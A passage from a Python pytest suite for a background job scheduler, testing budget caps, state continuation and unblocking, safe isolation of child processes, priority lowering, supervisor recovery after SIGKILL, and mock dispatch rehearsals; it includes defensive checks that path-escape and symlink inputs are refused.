                                                "cadence_s": 60, "cap_usd": 1}]
    first = scheduler.enqueue_configured_streams(now=NOW)[0]
    scheduler.run_once({"stream": _published_schedule_success}, now=NOW)
    repeated = scheduler.enqueue_configured_streams(now=NOW + 86401)[0]
    assert repeated["id"] == first["id"]
    assert repeated["schedule_blocked_reason"] == "continuation_not_enabled"
    assert len(scheduler.status(now=NOW + 86401)["jobs"]) == 1


@pytest.mark.parametrize("source", ["missing", "corrupt", "escape", "symlink"])
def test_continuation_never_silently_restarts_empty_or_uses_corrupt_source(scheduler, tmp_path, source):
    scheduler.settings["background_streams"] = [{**payload(tmp_path, "stream"), "id": "safe",
        "cadence_s": 60, "cap_usd": 1, "inherit_previous": True}]
    first = scheduler.enqueue_configured_streams(now=NOW)[0]
    scheduler.run_once({"stream": success}, now=NOW)
    if source != "missing":
        state = Path(first["payload"]["out_dir"]) / "state"
        state.mkdir(parents=True)
        if source == "symlink":
            elsewhere = tmp_path / "must-not-read"
            elsewhere.write_text("v0001")
            (state / "CURRENT").symlink_to(elsewhere)
        else:
            (state / "CURRENT").write_text("../../must-not-read" if source == "escape" else "v0001")
        if source == "corrupt":
            (state / "v0001").mkdir()  # a version without a complete commit is not published
    attempted = scheduler.enqueue_configured_streams(now=NOW + 61)[0]
    assert attempted["id"] == first["id"] and attempted["enqueue_status"] == "blocked"
    assert attempted["schedule_blocked_reason"] == ("previous_state_unavailable" if source == "missing" else "invalid_previous_state")
    assert attempted["unblock"] == "evoh scheduler unblock safe --fresh"
    assert scheduler.status(now=NOW + 61)["counts"]["queued"] == 0


def test_unblock_fresh_lets_one_occurrence_start_without_inherited_state(scheduler, tmp_path):
    scheduler.settings["background_streams"] = [{**payload(tmp_path, "stream"), "id": "stuck",
        "cadence_s": 60, "cap_usd": 1, "inherit_previous": True}]
    first = scheduler.enqueue_configured_streams(now=NOW)[0]
    scheduler.run_once({"stream": success}, now=NOW)  # finished without publishing state
    assert scheduler.enqueue_configured_streams(now=NOW + 61)[0]["blocked_reason"] == "previous_state_unavailable"
    with pytest.raises(ValueError, match="--fresh"):
        scheduler.unblock_schedule("stuck", fresh=False)
    scheduler.unblock_schedule("stuck", fresh=True, now=NOW + 62)
    fresh = scheduler.enqueue_configured_streams(now=NOW + 63)[0]
    assert fresh["enqueue_status"] == "added" and fresh["id"] != first["id"] and fresh["fresh_after_unblock"]
    assert "from_state" not in fresh["payload"]
    scheduler.run_once({"stream": success}, now=NOW + 63)
    # One occurrence only: the override is consumed.
    assert scheduler.enqueue_configured_streams(now=NOW + 200)[0]["enqueue_status"] == "blocked"


def test_from_state_must_be_absolute_and_output_cannot_mutate_source(scheduler, tmp_path):
    with pytest.raises(ValueError, match="absolute path"):
        validate_payload("stream", payload(tmp_path, "stream", from_state="state/v0001"))
    source = tmp_path / "source" / "state" / "v0001"
    for output in (source, source / "nested", source.parent):
        with pytest.raises(SchedulerError, match="read-only"):
            scheduler.enqueue("stream", payload(tmp_path, "stream", from_state=str(source), out_dir=str(output)),
                              1, confirmed=True, now=NOW)
    assert not (scheduler.root / "queue.json").exists()


@pytest.mark.parametrize("mode", ["known", "unknown", "timeout"])
def test_distill_absolute_daily_ceiling_incremental_guard_and_repo_idle(scheduler, tmp_path, monkeypatch, mode):
    from core import daily, gateway
    from core.ledger import SubcallRefusedError

    repo = tmp_path / "repo"
    (repo / ".evoh").mkdir(parents=True)
    (repo / ".evoh" / "config.toml").write_text(
        '[daily]\nidle_minutes = 3\ndistill_cap_usd_per_day = 0.1\n[models]\ndistill = "evoh-offline/test"\n')
    root = tmp_path / "repo-data"
    data = daily.RepoData(repo, root).ensure()
    (data.root / "splits.jsonl").write_text(json.dumps({"session_id": "ses-one", "split": "DEV"}) + "\n")
    data.record_spend("distill", 0.4, at=time.time() - 86400)  # yesterday is not today's allowance
    data.record_spend("distill", 0.04)
    entered, ceilings = [], []

    class Service:
        def __init__(self, **kw):
            entered.append(kw)

        def __enter__(self):
            return self

        def __exit__(self, *_args):
            pass

        def generate_exact(self, **kw):
            assert kw["options"]["maxOutputTokens"] == 8000
            if mode == "timeout":
                raise TimeoutError("must not create free retry")
            return SimpleNamespace(text='{"lessons": []}', cost=0.02 if mode == "known" else None)

    def pending(actual_data, model_fn, *, cap_usd_per_day, quiet_seconds):
        assert actual_data.root == data.root
        ceilings.append((cap_usd_per_day, quiet_seconds))
        if mode == "timeout":
            with pytest.raises(TimeoutError):
                model_fn("system", "user")
        else:
            model_fn("system", "user")
        with pytest.raises(SubcallRefusedError):
            model_fn("system", "must be refused before another dispatch")
        return {"distilled": int(mode != "timeout"), "errors": int(mode == "timeout")}

    monkeypatch.setattr(daily, "distill_pending", pending)
    monkeypatch.setattr(gateway, "OpenCodeGatewayService", Service)
    scheduler.enqueue("distill", payload(repo, "distill", data_root=str(root)), 0.05, now=NOW)
    result = scheduler.run_once({"distill": module._distill_in_process}, now=NOW)
    assert ceilings == [(pytest.approx(0.09), 180)]
    assert len(entered) == 1
    assert result["job"]["spent_usd"] == (0.02 if mode == "known" else 0.05)
    assert result["status"] == ("failed" if mode == "timeout" else "succeeded")


def test_distill_quiet_uses_installed_repository_idle_not_global_default(scheduler, tmp_path):
    (tmp_path / ".evoh").mkdir()
    (tmp_path / ".evoh" / "config.toml").write_text("[daily]\nidle_minutes = 1\n")
    scheduler.settings["quiet_s"] = 1800
    scheduler.enqueue("distill", payload(tmp_path, "distill", unloaded=False), 1, now=NOW)
    assert scheduler.run_once({"distill": success}, now=NOW + 59)["reason"] == "session_not_quiet"
    assert scheduler.run_once({"distill": success}, now=NOW + 61)["status"] == "succeeded"


def test_production_recommendation_child_without_runner_is_zero_spend(scheduler, tmp_path):
    scheduler.enqueue("recommend", payload(tmp_path, data_root=str(tmp_path / "recommend-data")), 1, now=NOW)
    result = scheduler.run_once(now=NOW)
    assert result["status"] == "succeeded", result
    assert result["job"]["spent_usd"] == 0
    assert "child" in result["job"]
    assert result["job"]["result"]["runner_configured"] is False
    assert "recommendations" not in result["job"]["result"]


def test_child_starts_outside_the_repository_with_a_safe_import_path(scheduler, tmp_path, monkeypatch):
    queued = scheduler.enqueue("recommend", payload(tmp_path), 1)
    poison = tmp_path / "do-not-read-launch-config.toml"
    poison.write_text("this is not valid TOML")
    monkeypatch.setenv("EVOH_CONFIG", str(poison))
    # An empty or relative PYTHONPATH entry would put the child's working directory on sys.path.
    monkeypatch.setenv("PYTHONPATH", os.pathsep + "relative/dir")
    observed = tmp_path / "child-environment.json"
    refused = []

    def handler(_job, ctx):
        code = ("import json,os,sys; open(sys.argv[1],'w').write(json.dumps({'cwd':os.getcwd(),"
                "'config':os.getenv('EVOH_CONFIG'),'path':sys.path,'safe':sys.flags.safe_path}))")
        rc = ctx.run_process([sys.executable, "-c", code, str(observed)])
        try:
            ctx.run_process([sys.executable, "-c", "pass"], cwd=tmp_path)
        except SchedulerError:
            refused.append(True)
        return {"spend_usd": 0, "exit_code": rc}

    assert scheduler.run_once({"recommend": handler})["status"] == "succeeded"
    seen = json.loads(observed.read_text())
    assert seen["cwd"] == str(scheduler.root / "jobs" / queued["id"])
    assert seen["config"] is None and seen["safe"] is True
    assert seen["path"][0] == str(PACKAGE_ROOT)
    assert not any(p in ("", seen["cwd"]) or not os.path.isabs(p) for p in seen["path"])
    assert refused == [True]  # a repository working directory is refused


def test_dispatch_exit_zero_with_failed_task_is_not_success(scheduler, tmp_path, monkeypatch):
    queued, _data, _row = confirmed_dispatch(tmp_path, scheduler)
    p = queued["payload"]
    out = Path(p["out_dir"])
    _successful_report(out, p["task_id"])
    stage = out / "blocks" / "block-000" / "staging" / f"{p['task_id']}.json"
    stage.write_text(json.dumps({"ok": False, "error": "no executor trajectory"}))
    monkeypatch.setattr(JobContext, "run_process", lambda *_args, **_kw: 0)
    result = scheduler.run_once(now=NOW)
    assert result["status"] == "failed"
    assert result["job"]["result"]["failed_task_ids"] == [p["task_id"]]
    assert result["job"]["result"]["selected_artifacts"] == []


def test_explicit_partial_stream_distinguishes_unstarted_tasks_from_failed_executors(tmp_path):
    out = tmp_path / "bounded-stream"
    _successful_report(out, "task-one")
    report = out / "stream_report.json"
    doc = json.loads(report.read_text())
    doc["partial"] = True
    report.write_text(json.dumps(doc))
    result = module._selected_results(out, ["task-one", "task-two"])
    assert result["partial"] is True and result["execution_failed"] is False
    assert result["uncommitted_task_ids"] == ["task-two"] and result["failed_task_ids"] == []
    stage = out / "blocks" / "block-000" / "staging" / "task-one.json"
    stage.write_text(json.dumps({"ok": False}))
    result = module._selected_results(out, ["task-one", "task-two"])
    assert result["execution_failed"] is True and result["failed_task_ids"] == ["task-one"]


def test_only_selected_task_deliverable_is_offered_not_replay_or_rejected_patch(tmp_path):
    out = tmp_path / "run"
    _successful_report(out, "task-one")
    work = out / "blocks" / "block-000" / "work" / "task-one" / "attempt-1"
    rows = []
    for run_id, label, role in (("chosen-run", "winner", "selection"), ("other-run", "loser", "selection"),
                                 ("replay-run", "replay", "reexecution")):
        directory = work / "h2" / "runs" / run_id
        directory.mkdir(parents=True)
        (directory / "deliverable.diff").write_text(f"selected code {run_id}\n")
        (directory / "workspace.patch").write_text("PRIVATE replay scaffolding; not a deliverable\n")
        (directory / "delivery.json").write_text(json.dumps({"kind": "diff", "delivered": True}))
        rows.append({"split": "DEV", "ok": True, "delivered": True, "run_id": run_id,
                     "metadata": {"label": label, "run_role": role}, "t0_passed": True, "full_pass": True})
    stage = out / "blocks" / "block-000" / "staging" / "task-one.json"
    stage.write_text(json.dumps({"ok": True, "telemetry": {"selected_label": "winner", "work_dir": str(work)},
                                "registry_entries": rows}))
    result = module._selected_results(out, ["task-one"])
    assert not result["execution_failed"] and result["result_applied"] is False
    assert [r["run_id"] for r in result["selected_artifacts"]] == ["chosen-run"]
    chosen = result["selected_artifacts"][0]
    assert chosen["path"].endswith("chosen-run/deliverable.diff")
    raw = Path(chosen["path"]).read_bytes()
    assert chosen["size"] == len(raw) and chosen["sha256"] == hashlib.sha256(raw).hexdigest()
    assert json.loads((out / "dispatch_result.json").read_text()) == result
    external = tmp_path / "outside.patch"
    external.write_text("must not be read/offered")
    artifact = Path(result["selected_artifacts"][0]["path"])
    artifact.unlink()
    artifact.symlink_to(external)
    assert module._selected_results(out, ["task-one"])["selected_artifacts"] == []


def test_cli_status_and_queue_read_user_level_settings_never_repository_config(scheduler, tmp_path, monkeypatch, capsys):
    from core import config

    called = []

    def repository_config(*_a, **_kw):
        raise AssertionError("scheduler status must not resolve a repository's config")

    monkeypatch.setattr(config, "load_config", repository_config)
    monkeypatch.setattr(config, "scheduler_settings", lambda *a, **kw: called.append(a) or dict(scheduler.settings))
    parser = argparse.ArgumentParser()
    add_scheduler_commands(parser.add_subparsers())
    for command in ("status", "queue"):
        args = parser.parse_args(["scheduler", command, "--root", str(scheduler.root), "--repo", str(tmp_path)])
        assert args.func(args) == 0
        assert isinstance(json.loads(capsys.readouterr().out), dict)
    assert len(called) == 2


def test_cli_stop_does_not_depend_on_valid_configuration(scheduler, monkeypatch, capsys):
    from core import config

    def broken(*_args, **_kw):
        raise AssertionError("stop must not load config")

    monkeypatch.setattr(config, "load_config", broken)
    assert module.main(["stop", "--root", str(scheduler.root), "--settings", "/nonexistent/settings.json"]) == 0
    assert json.loads(capsys.readouterr().out)["status"] == "already_stopped"


def test_reference_model_generated_histories(scheduler, tmp_path):
    """Independent integer-cent reference model, 200 generated enqueue/run steps.

    The oracle knows only FIFO and a wallet: admitted pending caps hold money;
    completion returns the unused amount. It does not call implementation helpers.
    """
    rng = random.Random(20261216)
    pending, spent_cents, completed = [], 0, []
    for index in range(200):
        if rng.randrange(3) != 0:
            cents = rng.randint(1, 120)
            expected = spent_cents + sum(c for _id, c in pending) + cents <= 1000
            try:
                job = scheduler.enqueue("recommend", payload(tmp_path), cents / 100,
                                        idempotency_key=f"generated-{index}", now=NOW)
            except BudgetRefused:
                assert not expected
            else:
                assert expected
                pending.append((job["id"], cents))
        else:
            actual_cents = rng.randint(0, pending[0][1]) if pending else 0
            result = scheduler.run_once({"recommend": lambda _j, _c: {"spend_usd": actual_cents / 100}}, now=NOW)
            if not pending:
                assert result["status"] == "idle"
            else:
                expected_id, _cap = pending.pop(0)
                assert result["job_id"] == expected_id
                spent_cents += actual_cents
                completed.append(expected_id)
        view = scheduler.status(now=NOW)
        assert view["budgets"]["recommend"]["spent_usd"] == pytest.approx(spent_cents / 100)
        assert view["budgets"]["recommend"]["committed_usd"] == pytest.approx(sum(c for _id, c in pending) / 100)
        assert view["counts"]["running"] == 0
        assert [j["id"] for j in view["jobs"] if j["state"] == "succeeded"] == completed


def _wait(predicate, timeout=5):
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if predicate():
            return
        time.sleep(0.02)
    raise AssertionError("bounded subprocess condition did not become true")


def test_i1_daemon_sigkill_cannot_overlap_surviving_production_child(scheduler, tmp_path):
    scheduler.enqueue("recommend", payload(tmp_path), 1, now=time.time())
    release = tmp_path / "release-child"
    marker = tmp_path / "child-started"
    code = """
import pathlib, sys, time
from core.scheduler import Scheduler
s = Scheduler(sys.argv[1], {'daily_budgets': {'recommend': 10}})
def handler(job, ctx):
    child = 'import pathlib,sys,time; pathlib.Path(sys.argv[1]).touch();\\nwhile not pathlib.Path(sys.argv[2]).exists(): time.sleep(0.02)'
    return {'spend_usd': 0, 'exit': ctx.run_process([sys.executable, '-c', child, sys.argv[2], sys.argv[3]])}
s.run_once({'recommend': handler})
"""
    proc = subprocess.Popen([sys.executable, "-c", code, str(scheduler.root), str(marker), str(release)],
                            stdout=subprocess.DEVNULL, stderr=subprocess.PIPE)
    child_pid = None
    try:
        _wait(marker.exists)
        _wait(lambda: bool(scheduler.status()["jobs"][0].get("child", {}).get("pid")))
        child_pid = scheduler.status()["jobs"][0]["child"]["pid"]
        proc.kill()
        proc.wait(timeout=5)
        assert scheduler.status()["status"] == "running"  # child still owns flock
        with pytest.raises(SchedulerBusy):
            Scheduler(scheduler.root, scheduler.settings).run_once({"recommend": success})
        release.touch()
        _wait(lambda: scheduler.status()["status"] == "stopped")
        scheduler.recover()
        assert scheduler.status()["jobs"][0]["state"] == "interrupted"
        assert scheduler.status()["jobs"][0]["spent_usd"] == 1
    finally:
        release.touch()
        if proc.poll() is None:
            proc.kill()
        proc.wait(timeout=5)
        if child_pid:
            try:
                os.killpg(child_pid, signal.SIGKILL)
            except ProcessLookupError:
                pass


def test_running_child_priority_is_lowered_once_per_process(scheduler, tmp_path, monkeypatch):
    scheduler.enqueue("recommend", payload(tmp_path), 1)
    lowered = []
    monkeypatch.setattr(module, "_lower_priority", lambda pid, settings: lowered.append(pid))

    def handler(_job, ctx):
        scheduler.heartbeat(tmp_path, "active-now")
        # Two priority checks happen while it runs; the same process is not lowered (or rescanned with ionice) twice.
        rc = ctx.run_process([sys.executable, "-c", "import time; time.sleep(module_check)".replace(
            "module_check", str(module.PRIORITY_CHECK_S + 0.5))])
        return {"spend_usd": 0, "exit_code": rc}

    assert scheduler.run_once({"recommend": handler})["status"] == "succeeded"
    assert len(lowered) == 1 and lowered[0] != os.getpid()


def test_real_running_child_changes_nice_and_ionice_after_late_heartbeat(scheduler, tmp_path):
    if os.getpriority(os.PRIO_PROCESS, os.getpid()) >= 19:
        pytest.skip("test process already runs at minimum CPU priority")
    scheduler.settings["nice"] = 19
    scheduler.enqueue("recommend", payload(tmp_path), 1)
    ready, release = tmp_path / "priority-ready.json", tmp_path / "priority-release"

    def handler(_job, ctx):
        code = ("import json,os,pathlib,sys,time; pathlib.Path(sys.argv[1]).write_text(json.dumps({'pid':os.getpid(),"
                "'nice':os.getpriority(os.PRIO_PROCESS,0)}));\n"
                "while not pathlib.Path(sys.argv[2]).exists(): time.sleep(0.02)")
        rc = ctx.run_process([sys.executable, "-c", code, str(ready), str(release)])
        return {"spend_usd": 0, "exit_code": rc}

    with ThreadPoolExecutor(1) as pool:
        future = pool.submit(scheduler.run_once, {"recommend": handler})
        try:
            _wait(ready.exists)
            original = json.loads(ready.read_text())
            assert original["nice"] < 19  # it really started BEFORE foreground activity
            scheduler.write_heartbeat(tmp_path, "foreground-after-launch")
            _wait(lambda: os.getpriority(os.PRIO_PROCESS, original["pid"]) == 19)
            if module.shutil.which("ionice"):
                _wait(lambda: "idle" in subprocess.run(["ionice", "-p", str(original["pid"])],
                                                       capture_output=True, text=True, check=True).stdout)
        finally:
            release.touch()
        assert future.result(timeout=5)["status"] == "succeeded"


def test_owner_publish_failure_cannot_leave_unlocked_reentrant_worker(scheduler, monkeypatch):
    write = module.atomic_write_json

    def broken(path, value):
        if path.name == "owner.json":
            raise OSError("fault before owner publish")
        return write(path, value)

    monkeypatch.setattr(module, "atomic_write_json", broken)
    with pytest.raises(OSError):
        with scheduler.worker():
            pytest.fail("must not acquire ownership after failed publication")
    assert scheduler._owner_fd is None
    monkeypatch.setattr(module, "atomic_write_json", write)
    with Scheduler(scheduler.root, scheduler.settings).worker():
        pass


def test_child_is_reaped_on_metadata_write_failure_before_next_job(scheduler, tmp_path, monkeypatch):
    scheduler.enqueue("recommend", payload(tmp_path), 1)
    saved = scheduler._save
    child_pid = []

    def fault(state):
        job = state["jobs"][0]
        # The launch intent is recorded before spawning; fail the write that records the spawned pid.
        if (job.get("child") or {}).get("pid") and job["state"] == "running":
            child_pid.append(job["child"]["pid"])
            raise OSError("injected metadata failure")
        return saved(state)

    monkeypatch.setattr(scheduler, "_save", fault)

    def handler(_job, ctx):
        ctx.run_process([sys.executable, "-c", "import time; time.sleep(20)"])
        pytest.fail("a metadata failure must propagate")

    result = scheduler.run_once({"recommend": handler})
    assert result["status"] == "failed"
    assert child_pid
    assert module._pid_identity(child_pid[0]) is None


def test_nice_and_ionice_are_applied_to_running_pid(scheduler, monkeypatch):
    changed, commands = [], []
    fake_pid = 1_000_000_007
    monkeypatch.setattr(os, "getpriority", lambda _which, _pid: 0)
    monkeypatch.setattr(os, "setpriority", lambda which, pid, value: changed.append((pid, value)))
    monkeypatch.setattr(module.shutil, "which", lambda _name: "/usr/bin/ionice")
    monkeypatch.setattr(module.subprocess, "run", lambda argv, **_kw: commands.append(argv))
    module._lower_priority(fake_pid, scheduler.settings)
    assert (fake_pid, 10) in changed
    assert ["/usr/bin/ionice", "-c", "3", "-p", str(fake_pid)] in commands


def test_the_daemon_keeps_its_own_priority_while_a_production_child_is_lowered(scheduler, tmp_path, monkeypatch):
    scheduler.enqueue("recommend", payload(tmp_path), 1, now=NOW)
    before = os.getpriority(os.PRIO_PROCESS, 0)
    lowered = []
    monkeypatch.setattr(module, "_lower_priority", lambda pid, _settings: lowered.append(pid))

    def evaluator(_job, context):
        scheduler.heartbeat(tmp_path, "foreground-arrived")
        rc = context.run_process([sys.executable, "-c", "import time; time.sleep(0.5)"])
        return {"spend_usd": 0, "exit_code": rc}

    monkeypatch.setattr(module, "production_handlers", lambda: {"recommend": evaluator})
    assert scheduler.run_once(now=NOW)["status"] == "succeeded"
    assert lowered and os.getpid() not in lowered
    assert os.getpriority(os.PRIO_PROCESS, 0) == before


def test_completed_run_ledger_cost_including_overage_is_authoritative(scheduler, tmp_path, monkeypatch):
    from core.ledger import BudgetLedger, ObservableUnits, ReservationState

    queued, _data, _row = confirmed_dispatch(tmp_path, scheduler)
    out = Path(queued["payload"]["out_dir"])
    out.mkdir(parents=True)
    with BudgetLedger(ObservableUnits(requests=1), journal_path=out / "ledger.jsonl") as ledger:
        reservation = ledger.reserve(ObservableUnits(requests=1), role="executor", purpose="test", task_id="task-one")
        ledger.dispatch(reservation.reservation_id)
        ledger.finish(reservation.reservation_id, outcome=ReservationState.SETTLED,
                      actual=ObservableUnits(requests=1), copilot_cost_usd=12)
    monkeypatch.setattr(JobContext, "run_process", lambda *_a, **_kw: 3)
    result = scheduler.run_once(now=NOW)
    assert result["status"] == "failed"
    assert result["job"]["spent_usd"] == 12
    assert scheduler.status(now=NOW)["budgets"]["dispatch"]["spent_usd"] == 12


def test_real_detached_start_stop_and_stale_stop_token_do_not_block_restart(scheduler):
    # Empty queue and zero model calls. Explicit settings avoid reading operator config.
    try:
        assert start(scheduler.root, scheduler.settings)["status"] == "started"
        assert start(scheduler.root, scheduler.settings)["status"] == "already_running"
        first_token = scheduler.status()["owner"]["token"]
        assert stop(scheduler.root, grace_s=3)["status"] == "stopped"
        assert start(scheduler.root, scheduler.settings)["status"] == "started"
        assert scheduler.status()["owner"]["token"] != first_token
        assert stop(scheduler.root, grace_s=3)["status"] == "stopped"
    finally:
        stop(scheduler.root, grace_s=1)


def _real_mock_dispatch_setup(tmp_path, *, enqueue=True):
    from core.config import DEFAULT_MECHANISMS
    from core.gateway import DEFAULT_OPENCODE_BIN
    from core.user_manifest import add_dev_tasks, init_user_manifest

    if not DEFAULT_OPENCODE_BIN.is_file():
        pytest.skip("real mock rehearsal needs the OpenCode binary")
    if not module.shutil.which("bwrap"):
        pytest.skip("real mock rehearsal needs Bubblewrap")
    repo = tmp_path / "operator-repo"
    repo.mkdir()
    (repo / "calc.py").write_text("def add(a, b):\n    return a + b\n")
    bundle = tmp_path / "tasks" / "tiny-python"
    (bundle / "workspace").mkdir(parents=True)
    (bundle / "workspace" / "calc.py").write_text((repo / "calc.py").read_text())
    (bundle / "brief.md").write_text("Check addition. Do not change working code.\n")
    check = "python3 -c 'from calc import add; assert add(1, 2) == 3'"
    (bundle / "task.json").write_text(json.dumps({
        "schema": "evoh.task/v1", "task_id": "tiny-python", "task_type": "command", "repository": "tiny-python",
        "brief": "brief.md", "checks": [{"name": "unit", "command": check, "timeout_s": 10, "mandatory": True}],
        "acceptance": {"command": check, "timeout_s": 10, "score": "exit_code"},
        "task_time": "2026-12-16T00:00:00Z", "band": "easy",
    }))
    manifest = init_user_manifest(tmp_path / "manifest.json")
    add_dev_tasks(manifest, [bundle])
    config = tmp_path / "mock-stream.toml"
    config.write_text("[stream]\nbase_runs = 1\nk = 1\nrefine_rounds = 0\nreexec_replicates = 1\n"
                      "step_cap = 4\nrollout_timeout_s = 40\nwarmup_blocks = 0\n"
                      "[mechanisms]\n" + "".join(f"{key} = false\n" for key in DEFAULT_MECHANISMS))
    run = tmp_path / "dispatched-run"
    queue = Scheduler(tmp_path / "scheduler", {"daily_budgets": {"dispatch": 1, "stream": 1, "recommend": 1},
                                               "supervisor_backoff_s": 0.2, "supervisor_backoff_max_s": 1.0})
    # An operator-confirmed stream job runs the same production stream CLI child as a dispatch.
    queued = queue.enqueue("stream", {"repo": str(repo), "manifest": str(manifest),
        "task_root": str(bundle.parent), "task_ids": ["tiny-python"], "out_dir": str(run),
        "config": str(config), "mock": True}, 0.5, confirmed=True) if enqueue else None
    return queue, queued, run, repo, config


def test_real_daemon_sigkill_is_restarted_by_its_supervisor_without_overlap_or_replay(tmp_path):
    # Real supervisor, daemon and production stream CLI, interrupted before model execution.
    # All declared models would be local mock regardless of where interruption lands.
    queue, queued, _run, repo, _config = _real_mock_dispatch_setup(tmp_path)
    follow = queue.enqueue("recommend", {"repo": str(repo)}, 0.25)
    try:
        assert start(queue.root, queue.settings)["status"] == "started"
        _wait(lambda: bool(queue.status()["jobs"][0].get("child", {}).get("pid")), timeout=30)
        snapshot = queue.status()
        daemon = snapshot["owner"]["pid"]
        child = snapshot["jobs"][0]["child"]["pid"]
        supervisor = snapshot["supervisor"]["pid"]
        assert os.getpgid(daemon) == daemon and supervisor != daemon
        assert os.getpgid(child) == child != daemon
        os.kill(daemon, signal.SIGKILL)
        assert queue.status()["status"] == "running"  # child, not daemon, owns the inherited flock
        with pytest.raises(SchedulerBusy):
            queue.recover()
        # The supervisor restarts the daemon, which waits for the surviving child instead of running beside it.
        _wait(lambda: queue.status()["supervisor"]["restarts_total"] == 1, timeout=15)
        assert queue.status()["supervisor"]["last_exit"]["signal"] == "SIGKILL"
        _wait(lambda: queue.status()["supervisor"]["state"] == "waiting_for_owner_lock", timeout=15)
        assert queue.status()["jobs"][0]["state"] == "running" and len(queue.status()["jobs"][0]["attempts"]) == 1
        os.killpg(child, signal.SIGTERM)  # the surviving child ends
        _wait(lambda: queue.status()["jobs"][1]["state"] == "succeeded", timeout=60)
        jobs = queue.status()["jobs"]
        # Recovered as interrupted and charged, never replayed; the queue then continued.
        assert jobs[0]["id"] == queued["id"] and jobs[0]["state"] == "interrupted" and len(jobs[0]["attempts"]) == 1
        assert jobs[0]["spent_usd"] == 0.5 and jobs[1]["id"] == follow["id"]
        assert queue.status()["owner"]["pid"] != daemon and queue.status()["supervisor"]["pid"] == supervisor
        assert stop(queue.root, grace_s=10)["status"] == "stopped"
        assert queue.status()["status"] == "stopped" and not queue.status()["supervisor"]["alive"]
    finally:
        stop(queue.root, grace_s=1)


@pytest.mark.skipif(os.environ.get("EVOH_SCHEDULER_MOCK_INTEGRATION") != "1",
                    reason="opt-in real OpenCode mock rehearsal (~2 minutes)")
def test_real_mock_dispatch_python_command_task(tmp_path):
    """Draft -> real sandboxed validation -> confirm -> real CLI/OpenCode/local mock stream; no external providers."""
    from core.daily import RepoData
    from core.dispatch import confirm_dispatch, dispatch_results, draft_dispatch

    queue, _unused, _run, _repo, config = _real_mock_dispatch_setup(tmp_path, enqueue=False)
    repo = git_checkout(tmp_path / "dispatch-checkout", {"calc.py": "def add(a, b):\n    return a + b\n"})
    (repo / ".evoh").mkdir()
    layer = repo / ".evoh" / "evoh.toml"
    layer.write_text(config.read_text())  # the repository layer is pinned into the job at confirmation
    data = RepoData(repo, tmp_path / "daily").ensure()
    check = "python3 -c 'from calc import add; assert add(1, 2) == 3'"
    draft = draft_dispatch(data, "ses-real", "Check addition. Do not change working code.", checks=[check],
                           acceptance=check, budget_usd=0.5)
    row = confirm_dispatch(data, draft["id"], operator_confirmed=True, scheduler=queue, mock=True,
                           expected_review_digest=draft["review_digest"])
    assert row["validation"]["ok"] is True and row["job"]["payload"]["config"] == str(layer.resolve())
    result = queue.run_once()
    log = queue.root / "jobs" / row["job"]["id"] / "process.log"
    assert result["status"] == "succeeded", log.read_text()[-12000:]
    run = Path(row["job"]["payload"]["out_dir"])
    report = json.loads((run / "stream_report.json").read_text())
    assert report["blocks"] == 1 and not report["errors"]
    assert report["plan"]["mode"] == "mock"
    assert report["plan"]["parallel"] == 1 and report["plan"]["cap_usd"] == 0.5
    assert result["job"]["spent_usd"] == 0
    assert result["job"]["result"]["selected_artifacts"] == []  # the local mock intentionally edits nothing
    shown = dispatch_results(data)[0]
    assert shown["state"] == "finished" and shown["result_applied"] is False and shown["patches"] == []
    assert (repo / "calc.py").read_text() == "def add(a, b):\n    return a + b\n"


def _tree_fingerprints(root):
    return {str(p.relative_to(root)): (hashlib.sha256(p.read_bytes()).hexdigest(), p.stat().st_mtime_ns)
            for p in root.rglob("*") if p.is_file()}


@pytest.mark.skipif(os.environ.get("EVOH_SCHEDULER_MOCK_INTEGRATION") != "1",
                    reason="opt-in real multi-block OpenCode mock continuation rehearsal")
def test_real_synthetic_state_and_two_scheduled_mock_streams_preserve_lineage_and_source(tmp_path):
    from core.block_stream import BlockFrozenStreamRunner
    from core.config import DEFAULT_MECHANISMS
    from core.lang_profiles import improve_scope, load_profile
    from core.user_manifest import add_dev_tasks

    queue, _unused, _run, repo, config = _real_mock_dispatch_setup(tmp_path, enqueue=False)
    queue.settings["daily_budgets"]["stream"] = 1
    root = tmp_path / "tasks"
    second_task = root / "tiny-python-two"
    module.shutil.copytree(root / "tiny-python", second_task)
    doc = json.loads((second_task / "task.json").read_text())
    doc["task_id"] = "tiny-python-two"
    (second_task / "task.json").write_text(json.dumps(doc))
    manifest = tmp_path / "manifest.json"
    add_dev_tasks(manifest, [second_task])
    config.write_text(config.read_text().replace("warmup_blocks = 0", "warmup_blocks = 0\nblock_size = 1"))
    profile = load_profile("generic")
    seed = BlockFrozenStreamRunner(out_dir=tmp_path / "synthetic-seed", profile=profile, require_manifest=False,
        repository="tiny-python", exec_scope="evoh/exec/python", improver_scope=improve_scope(profile),
        mechanisms={key: False for key in DEFAULT_MECHANISMS},
        before_model_call=lambda *_args: pytest.fail("synthetic seed must never call a model"))
    seed.run_stream([], lambda *_args: pytest.fail("an empty seed has no tasks"))
    source = seed.out_dir / "state" / (seed.state_root / "CURRENT").read_text().strip()
    source_before = _tree_fingerprints(seed.out_dir)
    task_ids = ["tiny-python", "tiny-python-two"]
    base = tmp_path / "recurring-outputs"
    queue.settings["background_streams"] = [{"id": "evolve", "repo": str(repo), "task_ids": task_ids,
        "task_roots": [str(root)], "manifests": [str(manifest)], "config": str(config), "mock": True,
        "out_dir": str(base), "from_state": str(source), "cap_usd": 0.5, "cadence_s": 0.01,
        "inherit_previous": True}]
    first = queue.enqueue_configured_streams()[0]
    first_result = queue.run_once()
    log = queue.root / "jobs" / first["id"] / "process.log"
    assert first_result["status"] == "succeeded", log.read_text()[-12000:]
    first_out = Path(first["payload"]["out_dir"])
    first_report = json.loads((first_out / "stream_report.json").read_text())
    assert first_report["blocks"] == first_report["blocks_planned"] == 2  # default is ALL blocks
    assert first_report["from_state"]["source_state_dir"] == str(source)
    assert first_report["plan"]["cap_usd"] == 0.5 and first_result["job"]["spent_usd"] == 0
    assert source_before == _tree_fingerprints(seed.out_dir)
    first_state_before = _tree_fingerprints(first_out / "state")
    second = queue.enqueue_configured_streams()[0]
    assert second["id"] != first["id"] and second["source_job_id"] == first["id"]
    assert Path(second["payload"]["out_dir"]).parent == first_out.parent == base
    assert second["payload"]["out_dir"] != first["payload"]["out_dir"]
    pinned = first_out / "state" / (first_out / "state" / "CURRENT").read_text().strip()
    assert second["payload"]["from_state"] == str(pinned)
    second_result = queue.run_once()
    log = queue.root / "jobs" / second["id"] / "process.log"
    assert second_result["status"] == "succeeded", log.read_text()[-12000:]
